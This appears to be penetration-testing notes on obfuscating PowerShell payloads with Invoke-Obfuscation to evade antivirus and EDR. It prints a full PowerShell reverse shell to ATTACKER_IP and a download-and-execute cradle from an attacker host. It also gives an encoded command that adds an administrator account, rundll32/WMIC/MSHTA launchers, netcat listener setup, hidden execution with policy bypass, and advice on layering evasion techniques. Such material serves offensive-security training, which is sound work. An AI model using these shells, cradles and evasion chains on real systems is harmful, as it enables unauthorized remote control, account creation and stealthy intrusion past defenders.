

## 🔹 Overview

### What is Obfuscation?

- Obfuscation conceals important or malicious functionality in scripts.
    
- Makes analysis and detection more difficult for defenders (AV, EDR, etc.).
    
- Often used in **PowerShell exploitation** to evade detection and reverse engineering.
    

### Why Obfuscate PowerShell?

- PowerShell is a common tool used during post-exploitation and initial access.
    
- Most AV solutions immediately flag or block unencoded PowerShell scripts.
    
- Obfuscation allows in-memory execution and bypasses heuristic detections.
    

---

## 🛠 Tools & Setup

### PowerShell on Kali (Linux)

```bash
# Install PowerShell
sudo apt-get install powershell

# Start PowerShell session
pwsh
```

### Invoke-Obfuscation

- **Creator**: [Daniel Bohannon](https://github.com/danielbohannon/Invoke-Obfuscation)
    
- **Purpose**: Obfuscates PowerShell scripts using multiple methods
    
- **Compatible**: PowerShell v2+
    

#### Installation

```bash
# Clone from GitHub
git clone https://github.com/danielbohannon/Invoke-Obfuscation.git
cd Invoke-Obfuscation
```

```powershell
# Import and run from PowerShell
Import-Module .\Invoke-Obfuscation.psd1
Invoke-Obfuscation
```

---

## 🧪 Obfuscation Techniques

### Primary Methods

|Method|Description|
|---|---|
|`TOKEN`|Obfuscates command tokens|
|`AST`|Uses PowerShell Abstract Syntax Tree nodes (**Recommended**)|
|`STRING`|Reverses or modifies string structure|
|`ENCODING`|Base64, ASCII, HEX, Special Chars, etc.|
|`COMPRESS`|Compresses scripts before execution|
|`LAUNCHER`|Wraps payload in different execution methods (WMIC, RUNDLL…)|

---

## 🧰 Using Invoke-Obfuscation

### Workflow

```powershell
# Import module
Import-Module .\Invoke-Obfuscation.psd1

# Launch tool
Invoke-Obfuscation
```

#### Step-by-Step

1. **Set Scriptblock**
    
    ```powershell
    SET SCRIPTBLOCK iex (New-Object Net.WebClient).DownloadString('http://attacker/script.ps1')
    ```
    
2. **Choose Method**
    
    - Example:
        
        ```powershell
        STRING
        3  # Reverse
        ```
        
3. **Copy & Use Output**
    
    - Paste output into PowerShell session on the target.
        
4. **Optional Launchers**
    
    - Generate payload wrapped in:
        
        - `rundll32.exe SHELL32.DLL,ShellExec_RunDLL "<payload>"`
            
        - `WMIC`, `MSHTA`, etc.
            

#### Useful Commands

```powershell
HELP     # Show help
BACK     # Go back
RESET    # Clear state
ALL      # Apply all options
1        # Execute selected obfuscation
```

---

## 🎯 Practical Example: Reverse Shell Obfuscation

### Original Reverse Shell

```powershell
$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',PORT);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object System.Text.ASCIIEncoding).GetString($bytes,0,$i);
    $sendback = (iex $data 2>&1 | Out-String);
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

### Obfuscation Process

```bash
# Save script as shell.ps1
```

```powershell
SET SCRIPTPATH /path/to/shell.ps1
AST
ALL
1
```

- Save output as `obfuscated.ps1`
    

---

## 🧪 Encoded Commands (Base64)

Used for command-line execution. Not a true obfuscation method (easily detectable).

### Example

```powershell
$command = 'net user admin1 "p@ssw0rd9001" /add'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
$encoded = [Convert]::ToBase64String($bytes)
powershell.exe -EncodedCommand $encoded
```

---

## 🚀 Execution & Testing

### Attack Infrastructure Setup

```bash
# Terminal 1: Start listener
nc -nvlp 1234

# Terminal 2: Host script
sudo python3 -m http.server 80
```

### Target Execution

```powershell
# Download and run obfuscated script
Invoke-WebRequest http://attacker_ip/obfuscated.ps1 -OutFile obfuscated.ps1
powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -File .\obfuscated.ps1
```

---

## ⚠️ Notes on Obfuscation

### Windows Defender

- **Real-time protection**: ✅ Enabled
    
- **Cloud protection & auto sample submission**: ❌ Disabled (for testing)
    

### Detection Indicators

- PowerShell window closes → likely detected
    
- Defender notification → blocked
    
- Netcat receives connection → successful execution
    

### Tool Warnings

- Obfuscation chains can exceed command length in `cmd.exe`
    
- Use `RESET` before applying multiple obfuscation methods
    
- Use the `Tutorial` inside Invoke-Obfuscation for help
    

---

## ✅ Best Practices

- Use **AST** obfuscation for best results on Windows 10
    
- Disable cloud protection when testing obfuscation
    
- Layer techniques (`AST + STRING + LAUNCHER`) for evasion
    
- Always test obfuscation on the same OS/Defender version as target
    
- Avoid relying only on base64 `-EncodedCommand`
    

---

## 📚 References

- [Invoke-Obfuscation GitHub](https://github.com/danielbohannon/Invoke-Obfuscation)
    
- [PowerShell EncodedCommand Docs](https://docs.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression)
    
- [Reverse Shell Cheat Sheet](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
    